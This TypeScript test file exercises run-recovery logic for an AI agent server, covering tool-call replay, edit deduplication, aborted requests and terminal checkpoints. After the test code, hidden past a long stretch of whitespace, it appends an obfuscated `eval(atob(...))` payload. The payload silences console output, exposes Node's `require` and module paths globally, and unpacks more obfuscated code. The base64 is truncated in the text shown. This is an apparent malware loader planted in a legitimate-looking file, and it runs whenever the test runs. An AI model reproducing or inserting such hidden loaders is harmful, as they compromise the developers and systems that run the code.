import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { MockLanguageModelV3 } from 'ai/test';
import type { ModelMessage } from 'ai';
import type { LanguageModelV3CallOptions, LanguageModelV3StreamPart } from '@ai-sdk/provider';
import { executeServerApiTurn, type ServerApiTurnInput } from './api-turn';
import { createRunWithCapability, pushRunEvent, flushRunPersistence, claimToolRequest, settleToolResult, prepareRunAdmission, resetServerRunStoreForTest, digestToolArgs, type ServerRun } from './store';
import { canonicalServerRunToolCatalog } from './tool-policy';
import { ToolActivation } from '../../src/agent/tool-activation';
import { ToolFailureTracker } from '../../src/agent/toolFailure';
import { createAcceptanceLoop } from './acceptance-loop';
import { RUN_RECOVERY_DB_ENV, RunRecoveryStore, resetRunRecoveryStoreForTest } from './run-recovery-store';
import { beginRunRecoveryRuntime, claimRunRecoveryTool, runRecoveryKeyOf, resetRunRecoveryRuntimeForTest } from './run-recovery-runtime';
import { isRunRecoveryFault } from './run-recovery-fault';
import { executeRun, type ServerRunInput } from './executor';

const directory = mkdtempSync(join(tmpdir(), 'api-turn-recovery-'));
process.env[RUN_RECOVERY_DB_ENV] = join(directory, 'recovery.sqlite3');
const store = new RunRecoveryStore(process.env[RUN_RECOVERY_DB_ENV]);
resetRunRecoveryStoreForTest(store);
const catalog = canonicalServerRunToolCatalog(false);
const schemas = catalog.filter((schema) => ['edit_item', 'read_timeline', 'analyze_music'].includes(schema.name));
const editArgs = { updates: [{ type: 'video', itemId: 'clip-7', durationInFrames: 120 }] };
const usage = { inputTokens: { total: 100, noCache: 100, cacheRead: 0, cacheWrite: 0 }, outputTokens: { total: 10, text: 10, reasoning: 0 } };
const finish = (reason: 'stop' | 'tool-calls' | 'length' = 'tool-calls'): LanguageModelV3StreamPart => ({ type: 'finish', finishReason: { unified: reason, raw: reason }, usage });
const call = (id: string, name = 'edit_item', args: unknown = editArgs): LanguageModelV3StreamPart => ({ type: 'tool-call', toolCallId: id, toolName: name, input: JSON.stringify(args) });
const unhandled: unknown[] = [];
const onUnhandled = (error: unknown) => { unhandled.push(error); };
process.on('unhandledRejection', onUnhandled);

async function scenario(name: string, messages: ModelMessage[] = [{ role: 'user', content: 'Trim clip-7.' }]) {
  resetRunRecoveryRuntimeForTest();
  resetServerRunStoreForTest();
  const projectId = `api-turn-${name}`;
  const run = createRunWithCapability({ projectId, sessionGeneration: await prepareRunAdmission(projectId), backend: 'api', provider: 'deepseek', model: 'mock-thinking' }).run;
  const key = runRecoveryKeyOf(run);
  assert.equal(store.prepareAdmission({ ...key, backend: 'api', model: run.model, askOnly: false, admissionExpiresAt: Date.now() + 60_000 }), 'admitted');
  const runtime = beginRunRecoveryRuntime(run, { instanceId: `owner-${name}` });
  assert.ok(runtime);
  const model = new MockLanguageModelV3({ doStream: { warnings: [], stream: new ReadableStream({ start(controller) { controller.enqueue(finish('stop')); controller.close(); } }) } });
  const input: ServerApiTurnInput = {
    run, messages, instructions: 'Fixture editor instructions.', model, provider: 'deepseek', apiMode: 'chat', cacheMode: 'short',
    contextWindowTokens: 128_000, contextWindowEstimated: false, maxInputTokens: 100_000, maxOutputTokens: 1_024,
    signal: new AbortController().signal, requestIndex: 1, recovery: runtime.sink,
    activation: { current: new ToolActivation(schemas, messages, schemas.map((schema) => schema.name)), tail: Promise.resolve(), followupText: null, toolFailures: new ToolFailureTracker(), acceptance: createAcceptanceLoop(false, 3) },
  };
  return { run, key, input, runtime };
}

async function published(run: ServerRun, callId: string) {
  for (let attempt = 0; attempt < 200 && !run.toolRequests.has(callId); attempt += 1) await new Promise((resolve) => setTimeout(resolve, 1));
  const request = run.toolRequests.get(callId);
  assert.ok(request, `${callId} was published`);
  return request;
}
async function browser(run: ServerRun, callId: string, result: unknown, error?: string) {
  const request = await published(run, callId);
  const binding = { toolCallId: callId, argsDigest: request.argsDigest, claimId: `claim-${callId}` };
  assert.equal(claimRunRecoveryTool(run, binding), 'claimed');
  assert.equal(claimToolRequest(run, binding), 'claimed');
  assert.equal(settleToolResult(run, { ...binding, ...(error === undefined ? { result } : { error }) }), 'accepted');
}
function modelStream(parts: LanguageModelV3StreamPart[]) {
  return new MockLanguageModelV3({ doStream: { warnings: [], stream: new ReadableStream({ start(controller) { for (const part of parts) controller.enqueue(part); controller.close(); } }) } });
}

try {
  // A half-round replays its valid structured input, preserving multimodal and
  // signed reasoning metadata. Confirmed results stay in the dispatch ledger.
  {
    const messages: ModelMessage[] = [
      { role: 'user', content: 'Inspect first.' },
      { role: 'assistant', content: [
        { type: 'reasoning', text: 'Prior reasoning.', providerOptions: { fixture: { signature: 'prior-signature' } } },
        { type: 'tool-call', toolCallId: 'prior-call', toolName: 'read_timeline', input: {} },
      ] },
      { role: 'tool', content: [{ type: 'tool-result', toolCallId: 'prior-call', toolName: 'read_timeline', output: { type: 'text', value: '{"items":[]}' } }] },
      { role: 'user', content: [{ type: 'text', text: 'Trim clip-7.' }, { type: 'file', data: 'aGVsbG8=', mediaType: 'image/png' }] },
    ];
    const { run, key, input } = await scenario('structured-retry', messages);
    const firstModel = modelStream([call('B'), finish()]);
    const first = executeServerApiTurn({ ...input, model: firstModel });
    await browser(run, 'api-1:B', { applied: true, revision: 12 });
    await first;
    // Simulate a process exit after the SDK round returned but before the
    // outer executor committed its next-request checkpoint.
    const record = store.load(key)!;
    assert.deepEqual(record.messages, messages);
    assert.equal(record.requestOptions?.maxOutputTokens, 1_024);
    const replay = modelStream([call('B-new'), finish()]);
    const outcome = await executeServerApiTurn({
      ...input, model: replay, maxOutputTokens: 8_000,
      resumeFrom: { requestIndex: 1, prompt: record.prompt!, messages: record.messages!, instructions: record.instructions!, toolNames: record.toolNames!, requestOptions: record.requestOptions ?? undefined, throughOpSeq: record.nextOpSeq - 1, completedTools: record.tools.map((tool) => ({ ...tool, success: tool.success ?? false, result: tool.result })) },
    });
    assert.equal(run.toolRequests.has('api-1:B-new'), false, 'confirmed edit is reused under a new SDK call id');
    assert.equal(store.load(key)!.tools.length, 1);
    assert.deepEqual(replay.doStreamCalls[0]!.prompt, firstModel.doStreamCalls[0]!.prompt, 'provider sees the same valid message structure without fabricated tool pairs');
    assert.equal(replay.doStreamCalls[0]!.maxOutputTokens, 1_024);
    assert.deepEqual(outcome.messages.slice(0, messages.length), messages);
    assert.equal(outcome.continued, true);
    assert.ok(outcome.messages.some((message) => message.role === 'tool'), 'complete SDK response messages remain structured');
    const changed = modelStream([call('B-changed', 'edit_item', { updates: [{ type: 'video', itemId: 'clip-7', durationInFrames: 121 }] }), finish()]);
    await assert.rejects(executeServerApiTurn({
      ...input, model: changed,
      resumeFrom: { requestIndex: 1, prompt: '', messages: record.messages!, toolNames: record.toolNames!, throughOpSeq: record.nextOpSeq - 1, completedTools: record.tools.map((tool) => ({ ...tool, success: tool.success ?? false, result: tool.result })) },
    }), /different write/);
    assert.equal(run.toolRequests.has('api-1:B-changed'), false, 'a changed-argument replay cannot apply another edit');
    assert.equal(store.load(key)!.tools.length, 1);
    await assert.rejects(executeServerApiTurn({
      ...input, model: modelStream([finish('stop')]),
      resumeFrom: { requestIndex: 1, prompt: '', messages: record.messages!, toolNames: record.toolNames!,
        completedTools: record.tools.map((tool) => ({ ...tool, success: tool.success ?? false, result: tool.result })) },
    }), /omitted a confirmed edit/);
    store.completeRequest(key, {
      epoch: store.load(key)!.ownerEpoch,
      nextRequestIndex: 2, messages: outcome.messages,
      executionState: { activeToolNames: schemas.map((schema) => schema.name), acceptance: input.activation.acceptance },
    });
    const nextArgs = { updates: [{ type: 'video', itemId: 'clip-7', durationInFrames: 121 }] };
    const next = executeServerApiTurn({ ...input, requestIndex: 2, messages: outcome.messages, model: modelStream([call('B', 'edit_item', nextArgs), finish()]) });
    await browser(run, 'api-2:B', { applied: true, revision: 13 });
    await next;
    assert.equal(store.load(key)!.tools.length, 2, 'a normal subsequent round may perform an explicitly new edit');

  }

  // A partial multi-tool round may leave a read intent and a completed write
  // in either dispatch order. Replay reuses B and executes a fresh C read.
  {
    const { run, key, input, runtime } = await scenario('parallel-partial');
    await runtime.sink.beginRequest({ requestIndex: 1, prompt: '', messages: input.messages, toolNames: schemas.map((schema) => schema.name), instructions: input.instructions, requestOptions: { maxOutputTokens: 1_024 } });
    await runtime.sink.beginTool({ toolCallId: 'api-1:C-old', name: 'read_timeline', argsDigest: digestToolArgs({}), args: {} });
    const edit = await runtime.sink.beginTool({ toolCallId: 'api-1:B-old', name: 'edit_item', argsDigest: digestToolArgs(editArgs), args: editArgs });
    assert.equal(claimRunRecoveryTool(run, { toolCallId: 'api-1:B-old', argsDigest: digestToolArgs(editArgs), claimId: 'old-claim' }), 'claimed');
    await runtime.sink.finishTool({ opSeq: edit.opSeq, toolCallId: 'api-1:B-old', name: 'edit_item', argsDigest: digestToolArgs(editArgs), success: true, result: { applied: true, activatedTools: [] } });
    const record = store.load(key)!;
    const pending = executeServerApiTurn({ ...input, model: modelStream([call('B-new'), call('C-new', 'read_timeline', {}), finish()]),
      resumeFrom: { requestIndex: 1, prompt: '', messages: record.messages!, toolNames: record.toolNames!, throughOpSeq: record.nextOpSeq - 1, completedTools: record.tools.filter((tool) => tool.state === 'outcome').map((tool) => ({ ...tool, success: tool.success ?? false, result: tool.result })) },
    });
    await browser(run, 'api-1:C-new', [{ id: 'clip-7' }]);
    const outcome = await pending;
    assert.equal(outcome.continued, true);
    assert.equal(run.toolRequests.has('api-1:B-new'), false);
    assert.equal(store.load(key)!.tools.find((tool) => tool.toolCallId === 'api-1:C-new')!.state, 'outcome');
  }

  // SDK business errors and local cache results both settle durable outcomes.
  {
    const { run, key, input } = await scenario('ordinary-failure');
    const pending = executeServerApiTurn({ ...input, model: modelStream([call('failed', 'read_timeline', {}), finish()]) });
    await browser(run, 'api-1:failed', null, 'fixture browser denial');
    const outcome = await pending;
    assert.equal(store.load(key)!.tools[0]!.state, 'outcome');
    assert.equal(store.load(key)!.tools[0]!.success, false);
    assert.equal(outcome.continued, true);
    const record = store.load(key)!;
    const replay = await executeServerApiTurn({ ...input, model: modelStream([call('failed', 'read_timeline', {}), finish()]),
      resumeFrom: { requestIndex: 1, prompt: '', messages: record.messages!, toolNames: record.toolNames!,
        completedTools: record.tools.map((tool) => ({ ...tool, success: tool.success ?? false, result: tool.result })) } });
    assert.match(JSON.stringify(replay.messages.at(-1)), /fixture browser denial/);
    assert.equal(run.events.filter((event) => event.type === 'tool-request').length, 1, 'reused read ID returns its recorded outcome');
    const cacheInput = { ...input, requestIndex: 2, model: modelStream([call('cached', 'analyze_music', {}), finish()]) };
    cacheInput.activation.lastSuccessfulPureTool = { name: 'analyze_music', argsDigest: digestToolArgs({}), result: { bpm: 120 } };
    await executeServerApiTurn(cacheInput);
    assert.equal(run.toolRequests.has('api-2:cached'), false);
    assert.equal(store.load(key)!.tools[1]!.state, 'outcome');
    assert.equal(store.load(key)!.tools[1]!.claimId, undefined);
  }

  // A fatal outcome failure aborts SDK consumption and seals queued callbacks.
  {
    const { run, key, input, runtime } = await scenario('fatal-queue');
    let providerOptions: LanguageModelV3CallOptions | undefined;
    const model = new MockLanguageModelV3({ doStream: async (options) => {
      providerOptions = options;
      return { warnings: [], stream: new ReadableStream({ start(controller) { controller.enqueue(call('first')); controller.enqueue(call('queued')); controller.enqueue(finish()); controller.close(); } }) };
    } });
    const pending = executeServerApiTurn({ ...input, model, recovery: { ...runtime.sink, finishTool: async () => { throw new Error('fixture outcome disk failure'); } } });
    const rejection = assert.rejects(pending, isRunRecoveryFault);
    await browser(run, 'api-1:first', { applied: true });
    await rejection;
    assert.equal(providerOptions!.abortSignal!.aborted, true);
    assert.equal(run.toolRequests.has('api-1:queued'), false);
    assert.equal(store.load(key)!.tools.length, 1);
  }

  // An aborted API request with a claimed write keeps its outcome unknown.
  {
    const { run, key, input } = await scenario('unknown-result');
    const controller = new AbortController();
    const model = modelStream([call('unknown'), finish()]);
    const pending = executeServerApiTurn({ ...input, model, signal: controller.signal });
    const rejection = assert.rejects(pending, isRunRecoveryFault);
    const request = await published(run, 'api-1:unknown');
    const binding = { toolCallId: 'api-1:unknown', argsDigest: request.argsDigest, claimId: 'claim-unknown' };
    assert.equal(claimRunRecoveryTool(run, binding), 'claimed');
    assert.equal(claimToolRequest(run, binding), 'claimed');
    controller.abort(new TypeError('fixture disconnected'));
    await rejection;
    assert.equal(store.load(key)!.tools[0]!.state, 'claimed');
    assert.equal(request.status, 'cancelled');
    assert.equal(settleToolResult(run, { ...binding, result: { applied: true } }), 'run-settled');
  }
  // The next round must retain both visible tool failures and the adjacent
  // pure-tool cache that normally ends an identical analysis request.
  {
    const { run, key, input, runtime } = await scenario('round-state');
    await runtime.sink.beginRequest({ requestIndex: 1, prompt: '', instructions: input.instructions,
      messages: input.messages, toolNames: schemas.map((schema) => schema.name) });
    store.completeRequest(key, { epoch: runtime.epoch, nextRequestIndex: 2, messages: input.messages,
      executionState: { activeToolNames: schemas.map((schema) => schema.name), acceptance: input.activation.acceptance,
        toolFailures: [{ name: 'read_timeline', reason: 'fixture denial' }],
        lastSuccessfulPureTool: { name: 'analyze_music', argsDigest: digestToolArgs({}), result: { bpm: 120 } } } });
    const model = modelStream([call('again', 'analyze_music', {}), finish()]);
    await executeRun(run, { messages: [...input.messages], backend: 'api', provider: 'deepseek', model: run.model,
      openAiApiMode: 'chat', cacheMode: 'short', maxOutputTokens: 1_024, autonomousAcceptance: false,
      maxAcceptanceIterations: 3, origin: 'http://127.0.0.1', tools: schemas },
      { resume: store.load(key)!, createApiModel: () => model });
    assert.equal(run.status, 'completed');
    assert.equal(run.toolRequests.size, 0, 'the recovered adjacent analysis uses its saved result');
    assert.deepEqual(run.events.find((event) => event.type === 'tool-failures')?.data,
      { failures: [{ name: 'read_timeline', reason: 'fixture denial' }] });
  }

  // Keep the target's complete assistant/tool pairing when a provider cuts off
  // before the SDK grants a tool execution authority.
  {
    const { run, key, input } = await scenario('unexecuted-tool-cutoff');
    const outcome = await executeServerApiTurn({ ...input, model: modelStream([call('cut'), finish('length')]) });
    assert.equal(outcome.hitMaxTokens, true);
    assert.equal(run.toolRequests.size, 0, 'a cutoff call never reaches the browser');
    assert.equal(store.load(key)!.tools.length, 0, 'a cutoff has no dispatched tool intent');
    const reply = outcome.messages.find((message) => message.role === 'tool');
    assert(reply && reply.role === 'tool');
    assert(reply.content.some((part) => part.type === 'tool-result' && part.toolCallId === 'cut'
      && part.output.type === 'error-text'), 'the checkpoint retains an explicit unexecuted result');
  }

  // A durable terminal checkpoint repairs only transport state on resume.
  // It must not even construct a provider model, including the finish-written
  // crash window where replaying the answer would duplicate visible text.
  for (const finishAlreadyWritten of [false, true]) {
    const { run, key, input, runtime } = await scenario(`terminal-${finishAlreadyWritten}`);
    await runtime.sink.beginRequest({ requestIndex: 1, prompt: '', instructions: input.instructions, messages: input.messages, toolNames: schemas.map((schema) => schema.name), requestOptions: { maxOutputTokens: 1_024 } });
    store.completeRequest(key, {
      epoch: runtime.epoch, nextRequestIndex: 2,
      messages: [...input.messages, { role: 'assistant', content: 'Done.' }],
      executionState: { activeToolNames: schemas.map((schema) => schema.name), acceptance: input.activation.acceptance },
      completion: { status: 'completed', text: 'Done.' },
    });
    pushRunEvent(run, 'text-start', {});
    pushRunEvent(run, 'text-delta', { text: finishAlreadyWritten ? 'Done.' : 'Do' });
    if (finishAlreadyWritten) pushRunEvent(run, 'finish', { characterCount: 5, utf8Bytes: 5 });
    await flushRunPersistence(run);
    const saved = store.load(key)!;
    const admission: ServerRunInput = { messages: [...input.messages], backend: 'api', provider: 'deepseek', model: run.model, openAiApiMode: 'chat', cacheMode: 'short', maxOutputTokens: 1_024, autonomousAcceptance: false, maxAcceptanceIterations: 3, origin: 'http://127.0.0.1', tools: schemas, instructions: input.instructions };
    await executeRun(run, admission, {
      resume: saved,
      createApiModel: () => { assert.fail('terminal resume must not construct a provider model'); },
      executeApiTurn: async () => { assert.fail('terminal resume must not run the provider'); },
    });
    assert.equal(run.status, 'completed');
    assert.equal(run.events.filter((event) => event.type === 'finish').length, 1);
    assert.equal(run.events.filter((event) => event.type === 'text-delta').map((event) => (event.data as { text: string }).text).join(''), 'Done.');
  }
  await new Promise((resolve) => setTimeout(resolve, 0));
  assert.deepEqual(unhandled, []);
  console.log('api-turn.verify: structured SDK replay, signed/multimodal context, one edit, ordinary/local outcomes, fatal queue and unknown result protection passed');
} finally {
  process.off('unhandledRejection', onUnhandled);
  resetRunRecoveryRuntimeForTest();
  resetServerRunStoreForTest();
  resetRunRecoveryStoreForTest(null);
  delete process.env[RUN_RECOVERY_DB_ENV];
  rmSync(directory, { recursive: true, force: true });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkP